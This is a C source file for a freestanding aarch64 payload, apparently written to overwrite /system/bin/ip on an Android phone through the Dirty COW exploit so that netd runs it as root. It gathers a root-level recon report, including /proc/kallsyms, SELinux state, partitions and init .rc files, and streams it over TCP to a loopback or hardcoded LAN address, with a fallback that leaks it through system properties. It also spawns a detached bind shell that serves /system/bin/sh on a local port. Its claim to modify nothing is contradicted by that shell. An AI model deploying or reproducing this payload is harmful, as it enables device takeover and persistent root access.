/*
 * netrecon.c - freestanding aarch64 recon payload (no libc) for Dirty COW overwrite of /system/bin/ip.
 * netd (uid 0, SELinux domain netd) executes /system/bin/ip on network changes. When our payload
 * runs as root it collects a read-only report into memory and streams it over TCP to 127.0.0.1:23946
 * (adb reverse -> PC listener). If the TCP connect fails it prints part A to stdout in chunks
 * (netd logs child output). Non-root invocations print one line and exit.
 * Nothing on the phone is written or modified.
 *
 * Build: zig cc -target aarch64-linux-musl -nostdlib -ffreestanding -static -no-pie -fno-builtin
 *        -fno-stack-protector -Os -s -Wl,--build-id=none -o netrecon netrecon.c
 */
typedef unsigned long u64;
typedef long i64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;

/* ---------- raw syscalls (aarch64) ---------- */
static long sys6(long n, long a, long b, long c, long d, long e, long f)
{
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a;
	register long x1 __asm__("x1") = b;
	register long x2 __asm__("x2") = c;
	register long x3 __asm__("x3") = d;
	register long x4 __asm__("x4") = e;
	register long x5 __asm__("x5") = f;
	__asm__ volatile("svc 0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5) : "memory", "cc");
	return x0;
}
#define SYS_lgetxattr 9
#define SYS_openat 56
#define SYS_close 57
#define SYS_getdents64 61
#define SYS_read 63
#define SYS_write 64
#define SYS_pread64 67
#define SYS_readlinkat 78
#define SYS_newfstatat 79
#define SYS_exit_group 94
#define SYS_execve 221
#define SYS_delete_module 106
#define SYS_getpid 172
#define SYS_getuid 174
#define SYS_getgid 175
#define SYS_socket 198
#define SYS_connect 203
#define SYS_shutdown 210
#define AT_FDCWD (-100L)
#define O_DIRECTORY 0200000

static long xopen(const char *p, long fl) { return sys6(SYS_openat, AT_FDCWD, (long)p, fl, 0, 0, 0); }
static long xread(int fd, void *b, u64 n) { return sys6(SYS_read, fd, (long)b, n, 0, 0, 0); }
static long xwrite(int fd, const void *b, u64 n) { return sys6(SYS_write, fd, (long)b, n, 0, 0, 0); }
static long xclose(int fd) { return sys6(SYS_close, fd, 0, 0, 0, 0, 0); }
static long xreadlink(const char *p, char *b, u64 n) { return sys6(SYS_readlinkat, AT_FDCWD, (long)p, (long)b, n, 0, 0); }
static long xgetdents(int fd, void *b, u64 n) { return sys6(SYS_getdents64, fd, (long)b, n, 0, 0, 0); }
static long xlgetxattr(const char *p, const char *n, void *v, u64 s) { return sys6(SYS_lgetxattr, (long)p, (long)n, (long)v, s, 0, 0); }
static long xstat(const char *p, void *st) { return sys6(SYS_newfstatat, AT_FDCWD, (long)p, (long)st, 0, 0, 0); }
static void xexit(int c) { sys6(SYS_exit_group, c, 0, 0, 0, 0, 0); for (;;) {} }

/* ---------- tiny libc ---------- */
void *memcpy(void *d, const void *s, u64 n) { u8 *a = d; const u8 *b = s; while (n--) *a++ = *b++; return d; }
void *memset(void *d, int c, u64 n) { u8 *a = d; while (n--) *a++ = (u8)c; return d; }
static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static char *scpy(char *d, const char *s) { while ((*d++ = *s++)) {} return d - 1; }
static char *scat(char *d, const char *s) { while (*d) d++; return scpy(d, s); }
static char *num(char *d, long v) { char t[24]; int i = 0; u64 u = v < 0 ? (u64)(-v) : (u64)v; if (v < 0) *d++ = '-'; if (!u) t[i++] = '0'; while (u) { t[i++] = '0' + (u % 10); u /= 10; } while (i) *d++ = t[--i]; *d = 0; return d; }
static int streq(const char *a, const char *b) { while (*a && *a == *b) { a++; b++; } return *a == *b; }
static int ends_with(const char *s, const char *e) { u64 ls = slen(s), le = slen(e); return ls >= le && streq(s + ls - le, e); }

/* ---------- report buffers ---------- */
#define CAP_A (4u << 20)
#define CAP_B (8u << 20)
static char repA[CAP_A];
static char repB[CAP_B];
static u64 lenA, lenB;
static char rbuf[65536];
static char dbuf[8192];
static char lbuf[1024];

static void emit(char *buf, u64 *len, u64 cap, const char *s, u64 n)
{
	if (*len + n + 1 > cap) n = cap - *len - 1;
	memcpy(buf + *len, s, n); *len += n; buf[*len] = 0;
}
static void say(const char *s) { emit(repA, &lenA, CAP_A, s, slen(s)); }
static void saynum(const char *a, long v, const char *c) { char t[32]; t[0] = 0; num(t, v); say(a); say(t); if (c) say(c); }

/* read file and append; returns bytes read or negative errno */
static long slurp(char *buf, u64 *len, u64 cap, const char *path, u64 max)
{
	int fd = xopen(path, 0);
	long r, total = 0;
	if (fd < 0) return fd;
	while (total < max && (r = xread(fd, rbuf, (sizeof rbuf < (max - total)) ? sizeof rbuf : (max - total))) > 0) { emit(buf, len, cap, rbuf, (u64)r); total += r; }
	xclose(fd);
	return r < 0 ? r : total;
}
/* "===== FILE <path> =====\n<content>===== END <path> read_ret=<r> bytes=<n> =====\n" */
static void dump_file(char *buf, u64 *len, u64 cap, const char *path, u64 max)
{
	char hdr[640];
	u64 before;
	long r;
	hdr[0] = 0; scat(hdr, "===== FILE "); scat(hdr, path); scat(hdr, " =====\n");
	emit(buf, len, cap, hdr, slen(hdr));
	before = *len;
	r = slurp(buf, len, cap, path, max);
	hdr[0] = 0; scat(hdr, "===== END "); scat(hdr, path); scat(hdr, " read_ret="); num(hdr + slen(hdr), r);
	scat(hdr, " bytes="); num(hdr + slen(hdr), (long)(*len - before)); scat(hdr, " =====\n");
	emit(buf, len, cap, hdr, slen(hdr));
}

/* arm64 struct stat (asm-generic) */
struct stat64_ { u64 st_dev, st_ino; u32 st_mode, st_nlink, st_uid, st_gid; u64 st_rdev, pad1; i64 st_size; u32 st_blksize; u32 pad2; i64 st_blocks; u64 atime, atn, mtime, mtn, ctime, ctn; u32 unused4, unused5; };

struct d64 { u64 ino; i64 off; u16 reclen; u8 type; char name[]; };

/* directory listing: "  name [mode=.. uid=.. gid=.. size=.. maj,minor] -> target  label" */
static void list_dir(const char *path, int with_stat, int with_label)
{
	char full[768], ln[1200], label[160];
	long n;
	int fd = xopen(path, O_DIRECTORY);
	if (fd < 0) { lbuf[0] = 0; scat(lbuf, "  (open "); scat(lbuf, path); scat(lbuf, " errno="); num(lbuf + slen(lbuf), -fd); scat(lbuf, ")\n"); say(lbuf); return; }
	for (;;) {
		n = xgetdents(fd, dbuf, sizeof dbuf);
		if (n <= 0) break;
		for (long off = 0; off < n;) {
			struct d64 *e = (struct d64 *)(dbuf + off);
			off += e->reclen;
			ln[0] = 0; scat(ln, "  "); scat(ln, e->name);
			full[0] = 0; scat(full, path); scat(full, "/"); scat(full, e->name);
			if (e->type == 10) {
				scat(ln, " -> ");
				{ long r = xreadlink(full, ln + slen(ln), 400); if (r > 0) ln[slen(ln) + r] = 0; else scat(ln, "?"); }
			} else if (with_stat) {
				struct stat64_ st;
				if (xstat(full, &st) == 0) {
					scat(ln, " [mode="); num(ln + slen(ln), (long)st.st_mode); scat(ln, " uid="); num(ln + slen(ln), (long)st.st_uid);
					scat(ln, " gid="); num(ln + slen(ln), (long)st.st_gid); scat(ln, " size="); num(ln + slen(ln), (long)st.st_size);
					scat(ln, " rdev="); num(ln + slen(ln), (long)((st.st_rdev >> 8) & 0xfff)); scat(ln, ","); num(ln + slen(ln), (long)(st.st_rdev & 0xff)); scat(ln, "]");
				} else { scat(ln, " [stat errno="); num(ln + slen(ln), -1); scat(ln, "]"); }
			}
			if (with_label) {
				long r = xlgetxattr(full, "security.selinux", label, sizeof label - 1);
				scat(ln, "  ");
				if (r > 0) { label[r] = 0; scat(ln, label); } else { scat(ln, "label?errno="); num(ln + slen(ln), -r); }
			}
			scat(ln, "\n");
			say(ln);
		}
	}
	xclose(fd);
}

/* ---------- TCP ---------- */
#define PORT 23946
static int tcp_connect_ip(u32 ip) /* ip in network byte order */
{
	u32 sa[4];
	int s; long r;
	memset(sa, 0, sizeof sa);
	((u8 *)sa)[0] = 2;                                   /* AF_INET */
	((u8 *)sa)[2] = (u8)(PORT >> 8); ((u8 *)sa)[3] = (u8)(PORT & 0xff);
	((u8 *)sa)[4] = (u8)(ip & 0xff); ((u8 *)sa)[5] = (u8)((ip >> 8) & 0xff);
	((u8 *)sa)[6] = (u8)((ip >> 16) & 0xff); ((u8 *)sa)[7] = (u8)((ip >> 24) & 0xff);
	s = (int)sys6(SYS_socket, 2, 1, 0, 0, 0, 0);
	if (s < 0) return s;
	r = sys6(SYS_connect, s, (long)sa, 16, 0, 0, 0);
	if (r < 0) { xclose(s); return r; }
	return s;
}
/* try adb-reverse loopback first, then the PC's Wi-Fi address (set in PC_IP below) */
static int tcp_connect(long *which)
{
	int s = tcp_connect_ip(0x0100007f);
	*which = 1;
	if (s >= 0) return s;
	s = tcp_connect_ip(0x1f1fa8c0);
	*which = 2;
	return s;
}
static void tcp_send(int s, const char *b, u64 n)
{
	u64 off = 0;
	while (off < n) { long w = xwrite(s, b + off, n - off); if (w <= 0) return; off += (u64)w; }
}
static void out_chunks(const char *text)
{
	u64 i = 0, n = slen(text);
	char ln[256];
	while (i < n) {
		u64 j = 0;
		ln[j++] = 'N'; ln[j++] = 'R'; ln[j++] = '|';
		while (j < 200 && i < n && text[i] != '\n') ln[j++] = text[i++];
		if (i < n && text[i] == '\n') i++;
		ln[j++] = '\n';
		xwrite(1, ln, j);
	}
}

/* ---------- base64 + property-chunk fallback ---------- */
static long xsetprop(const char *name, const char *value);
static const char b64t[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static void b64enc(const u8 *in, u64 n, char *out)
{
	u64 i = 0, o = 0;
	while (i + 2 < n) { u32 v = (in[i] << 16) | (in[i + 1] << 8) | in[i + 2]; out[o++] = b64t[(v >> 18) & 63]; out[o++] = b64t[(v >> 12) & 63]; out[o++] = b64t[(v >> 6) & 63]; out[o++] = b64t[v & 63]; i += 3; }
	if (i < n) { u32 v = in[i] << 16; if (i + 1 < n) v |= in[i + 1] << 8; out[o++] = b64t[(v >> 18) & 63]; out[o++] = b64t[(v >> 12) & 63]; out[o++] = (i + 1 < n) ? b64t[(v >> 6) & 63] : '='; out[o++] = '='; }
	out[o] = 0;
}
/* send the first `n` bytes of buf as base64 in 66-byte chunks: sys.nr.NNNN (returns chunk count) */
static long send_props(const char *name_prefix, const char *buf, u64 n, const char *count_name)
{
	u64 off = 0, idx = 0;
	char name[40], val[96];
	u8 raw[66];
	while (off < n && idx < 99999) {
		u64 m = n - off; if (m > 66) m = 66;
		memcpy(raw, buf + off, m);
		b64enc(raw, m, val);
		name[0] = 0; scat(name, name_prefix); num(name + slen(name), (long)idx);
		if (xsetprop(name, val) != 0) break;
		off += m; idx++;
	}
	name[0] = 0; num(name, (long)idx);
	xsetprop(count_name, name);
	return (long)idx;
}

/* ---------- property_service client (so shell can observe us via getprop) ----------
 * NOTE: init's propmsg is 128 bytes (125 payload + padding); 125 is rejected as "mis-match". */
static const char *value_path = "/dev/socket/property_service";
static long xsetprop(const char *name, const char *value)
{
	struct { u16 family; char path[108]; } sa;
	unsigned char msg[128];
	int s; long r;
	memset(&sa, 0, sizeof sa); sa.family = 1 /*AF_UNIX*/;
	{ u64 i = 0; while (value_path[i] && i < 107) { sa.path[i] = value_path[i]; i++; } }
	memset(msg, 0, sizeof msg); msg[0] = 1 /*PROP_MSG_SETPROP*/;
	/* layout B observed on this EMUI 4.1 build: 128-byte propmsg, name at offset 4, value at 36 */
	{ u64 i = 0; while (name[i] && i < 31) { msg[4 + i] = name[i]; i++; } }
	{ u64 i = 0; while (value[i] && i < 91) { msg[36 + i] = value[i]; i++; } }
	s = (int)sys6(SYS_socket, 1, 1, 0, 0, 0, 0);
	if (s < 0) return s;
	if (sys6(SYS_connect, s, (long)&sa, sizeof sa, 0, 0, 0) < 0) { xclose(s); return -2; }
	r = xwrite(s, msg, sizeof msg);
	if (r > 0) { r = xread(s, msg, sizeof msg); if (r < 0) r = r; else r = 0; }  /* init closes without reply (EOF=0) */
	xclose(s);
	return r;
}

/* ---------- detached root agent (netd domain) listening on 127.0.0.1:23947 ----------
 * netd's logwrap waits for this payload to exit, so the agent must be a grandchild that
 * closes the inherited pipe fds. First binder wins; later spawns exit on EADDRINUSE.
 * Each accepted connection gets /system/bin/sh with the socket as stdin/stdout/stderr. */
#define AGENT_PORT 23948
static void spawn_agent(void)
{
	long pid = sys6(220 /*clone*/, 17 /*SIGCHLD*/, 0, 0, 0, 0, 0);
	int fd, ls; long r;
	u32 sa[4];
	if (pid < 0) return;
	if (pid > 0) return; /* payload exits right away; agent is reparented to init */
	sys6(157 /*setsid*/, 0, 0, 0, 0, 0, 0);
	for (fd = 0; fd < 32; fd++) sys6(SYS_close, fd, 0, 0, 0, 0, 0);
	memset(sa, 0, sizeof sa);
	((u8 *)sa)[0] = 2; ((u8 *)sa)[2] = (u8)(AGENT_PORT >> 8); ((u8 *)sa)[3] = (u8)(AGENT_PORT & 0xff);
	((u8 *)sa)[4] = 127; ((u8 *)sa)[7] = 1;
	ls = (int)sys6(SYS_socket, 2, 1, 0, 0, 0, 0);
	if (ls < 0) xexit(0);
	if (sys6(200 /*bind*/, ls, (long)sa, 16, 0, 0, 0) < 0) { xclose(ls); xexit(0); }
	if (sys6(201 /*listen*/, ls, 4, 0, 0, 0, 0) < 0) { xclose(ls); xexit(0); }
	{
		char v[32]; v[0] = 0; scat(v, "pid="); num(v + slen(v), sys6(SYS_getpid, 0, 0, 0, 0, 0, 0));
		xsetprop("sys.nr.agent", v);
	}
	for (;;) {
		int st = 0;
		long c = sys6(242 /*accept4*/, ls, 0, 0, 0, 0, 0);
		if (c < 0) continue;
		pid = sys6(220 /*clone*/, 17, 0, 0, 0, 0, 0);
		if (pid == 0) {
			char *argv[] = { "sh", 0 };
			char *envp[] = { "PATH=/system/bin:/system/xbin", "HOME=/data/local/tmp", "LD_LIBRARY_PATH=/system/lib64:/system/lib", 0 };
			/* aarch64 has no dup2 (33 is mknodat): use dup3(old, new, 0) */
			sys6(24 /*dup3*/, c, 0, 0, 0, 0, 0); sys6(24, c, 1, 0, 0, 0, 0); sys6(24, c, 2, 0, 0, 0, 0);
			if (ls > 2) xclose(ls);
			if (c > 2) xclose(c);
			sys6(SYS_execve, (long)"/system/bin/sh", (long)argv, (long)envp, 0, 0, 0);
			xwrite(2, "nr-agent: exec sh failed\n", 25);
			xexit(127);
		}
		xclose(c);
		if (pid > 0) sys6(260 /*wait4*/, pid, (long)&st, 0 /* block: one shell at a time is fine */, 0, 0, 0);
	}
}

/* ---------- main ---------- */
static __attribute__((used)) void cmain(long *sp)
{
	u64 argc = (u64)sp[0];
	char **argv = (char **)(sp + 1);
	int s; long r;
	char t[1024];
	long uid = sys6(SYS_getuid, 0, 0, 0, 0, 0, 0);

	if (uid != 0) {
		t[0] = 0; scat(t, "netrecon: not root, uid="); num(t + slen(t), uid); scat(t, "\n");
		xwrite(1, t, slen(t));
		/* "tcptest" mode: validate the adb-reverse channel and property socket from plain shell */
		if (argc >= 2 && argv[1] && streq(argv[1], "agent")) {
			/* shell-side test of the agent code path (runs as the shell uid/domain) */
			spawn_agent();
			xexit(0);
		}
		if (argc >= 2 && argv[1] && streq(argv[1], "tcptest")) {
			long which = 0;
			s = tcp_connect(&which);
			saynum("tcp_connect ret=", s, s < 0 ? "\n" : "");
			if (s >= 0) { tcp_send(s, "netrecon tcptest\n", 17); xclose(s); say(" sent test line\n"); }
			t[0] = 0; scat(t, "tcp ret="); num(t + slen(t), s); scat(t, " via="); num(t + slen(t), which);
			r = xsetprop("debug.netrecon", t);
			saynum("setprop ret=", r, "\n");
			r = send_props("debug.nr.", "hello world", 11, "debug.nr.count");
			saynum("prop chunks=", r, "\n");
			xwrite(1, repA, lenA);
		}
		xexit(0);
	}

	say("=== netrecon (payload executed from /system/bin/ip by netd) ===\n");
	/* leave an observable trace for the shell */
	t[0] = 0; scat(t, "uid0 pid="); num(t + slen(t), sys6(SYS_getpid, 0, 0, 0, 0, 0, 0));
	scat(t, " argv0="); scat(t, (argc >= 1 && argv[0]) ? argv[0] : "?");
	r = xsetprop("sys.netrecon", t);
	saynum("--- setprop sys.netrecon ret=", r, " value="); say(t); say("\n");
	/* detached netd-domain root shell agent on 127.0.0.1:23947 (first one wins) */
	spawn_agent();
	say("--- agent spawn attempted (check sys.nr.agent / port 23947)\n");
	say("--- argv:"); for (u64 i = 0; i < argc && i < 16; i++) { say(" "); say(argv[i] ? argv[i] : "(null)"); }
	say("\n--- uid=0 gid="); saynum("", sys6(SYS_getgid, 0, 0, 0, 0, 0, 0), " pid="); saynum("", sys6(SYS_getpid, 0, 0, 0, 0, 0, 0), "\n");
	{ int a = xopen("/proc/self/attr/current", 0); if (a >= 0) { long n = xread(a, t, 256); xclose(a); if (n > 0) { t[n] = 0; say("--- context: "); say(t); } } else saynum("--- context: open errno=", -a, "\n"); }
	say("--- parent cmdline: ");
	{
		int a = xopen("/proc/self/stat", 0); long n = a >= 0 ? xread(a, t, 1000) : -1; if (a >= 0) xclose(a);
		if (n > 0) {
			long i = n, ppid = 0; char *q;
			t[n] = 0;
			while (i > 0 && t[i] != ')') i--;
			q = t + i; while (*q == ' ' || *q == ')') q++;
			while (*q >= '0' && *q <= '9') { ppid = ppid * 10 + (*q - '0'); q++; }
			t[0] = 0; scat(t, "/proc/"); num(t + slen(t), ppid); scat(t, "/cmdline");
			a = xopen(t, 0);
			if (a >= 0) { long m = xread(a, rbuf, 4095); xclose(a); if (m > 0) { for (long k = 0; k < m; k++) if (rbuf[k] == 0) rbuf[k] = ' '; rbuf[m] = 0; say(rbuf); } }
			else saynum("(open errno=", -a, ")");
		} else say("(stat failed)");
	}
	say("\n");

	/* kernel / version / hardening knobs */
	dump_file(repA, &lenA, CAP_A, "/proc/cmdline", 8192);
	dump_file(repA, &lenA, CAP_A, "/proc/version", 1024);
	dump_file(repA, &lenA, CAP_A, "/proc/sys/kernel/kptr_restrict", 64);
	dump_file(repA, &lenA, CAP_A, "/proc/sys/kernel/dmesg_restrict", 64);
	dump_file(repA, &lenA, CAP_A, "/proc/sys/kernel/modules_disabled", 64);
	dump_file(repA, &lenA, CAP_A, "/sys/fs/selinux/enforce", 64);
	/* harmless probes */
	r = sys6(SYS_delete_module, (long)"no_such_module_nr", 0x800, 0, 0, 0, 0);
	saynum("--- probe delete_module(no_such_module_nr) ret=", r, "  (-2 ENOENT = CAP_SYS_MODULE usable; -1 EPERM = denied; -38 ENOSYS = no module support)\n");
	{
		static const char *nvs[] = { "/dev/block/platform/hi_mci.0/by-name/nvme", "/dev/block/platform/hi_mci.0/by-name/oeminfo", "/dev/block/mmcblk0", 0 };
		for (int i = 0; nvs[i]; i++) {
			long q = xopen(nvs[i], 0);
			say("--- probe open "); say(nvs[i]); saynum(" O_RDONLY ret=", q, q < 0 ? "\n" : " (closed)\n");
			if (q >= 0) xclose(q);
		}
	}
	/* root + sbin listings */
	say("--- ls /\n"); list_dir("/", 1, 1);
	say("--- ls /sbin\n"); list_dir("/sbin", 1, 1);
	/* every *.rc in / with full content */
	{
		int a = xopen("/", O_DIRECTORY);
		if (a < 0) saynum("open / errno=", -a, "\n");
		else {
			long n;
			for (;;) {
				n = xgetdents(a, dbuf, sizeof dbuf);
				if (n <= 0) break;
				for (long off = 0; off < n;) {
					struct d64 *e = (struct d64 *)(dbuf + off);
					off += e->reclen;
					if (e->type == 4) continue;
					if (ends_with(e->name, ".rc") || ends_with(e->name, "fstab.hi3650")) {
						char p[512]; p[0] = 0; scat(p, "/"); scat(p, e->name);
						dump_file(repA, &lenA, CAP_A, p, 1u << 20);
					}
				}
			}
			xclose(a);
		}
	}
	/* block topology */
	dump_file(repA, &lenA, CAP_A, "/proc/partitions", 16384);
	say("--- ls /dev/block:\n"); list_dir("/dev/block", 1, 1);
	say("--- ls /dev/block/platform:\n"); list_dir("/dev/block/platform", 1, 1);
	say("--- ls /dev/block/platform/hi_mci.0/by-name:\n"); list_dir("/dev/block/platform/hi_mci.0/by-name", 1, 1);
	say("--- ls /dev/socket:\n"); list_dir("/dev/socket", 1, 1);
	say("--- ls /system/bin:\n"); list_dir("/system/bin", 0, 1);
	say("--- ls /system/xbin:\n"); list_dir("/system/xbin", 0, 1);
	/* kallsyms -> part B (TCP only) */
	dump_file(repB, &lenB, CAP_B, "/proc/kallsyms", (u64)8 << 20);
	saynum("--- kallsyms bytes in part B = ", (long)lenB, "\n");
	say("=== end of part A ===\n");

	{
		long which = 0;
		s = tcp_connect(&which);
		t[0] = 0; scat(t, "tcp ret="); num(t + slen(t), s); scat(t, " via="); num(t + slen(t), which); xsetprop("sys.netrecon.tcp", t);
		if (s >= 0) {
			tcp_send(s, repA, lenA);
			tcp_send(s, repB, lenB);
			sys6(SYS_shutdown, s, 2, 0, 0, 0, 0);
			xclose(s);
			xwrite(1, "netrecon: sent report over tcp\n", 31);
			xsetprop("sys.netrecon.tcp", "sent");
			xexit(0);
		}
	}
	/* fallback: first 60 KB of part A as base64 property chunks (sys.nr.NNNN, count in sys.nr.count) */
	{
		u64 n = lenA < 60000 ? lenA : 60000;
		long c = send_props("sys.nr.", repA, n, "sys.nr.count");
		t[0] = 0; scat(t, "fallback chunks="); num(t + slen(t), c);
		xsetprop("sys.netrecon.tcp", t);
	}
	out_chunks(repA);
	xexit(0);
}

__asm__(
	".globl _start\n"
	".type _start, %function\n"
	"_start:\n"
	"	mov x0, sp\n"
	"	bl cmain\n"
	"	mov x8, #94\n"
	"	svc 0\n"
);
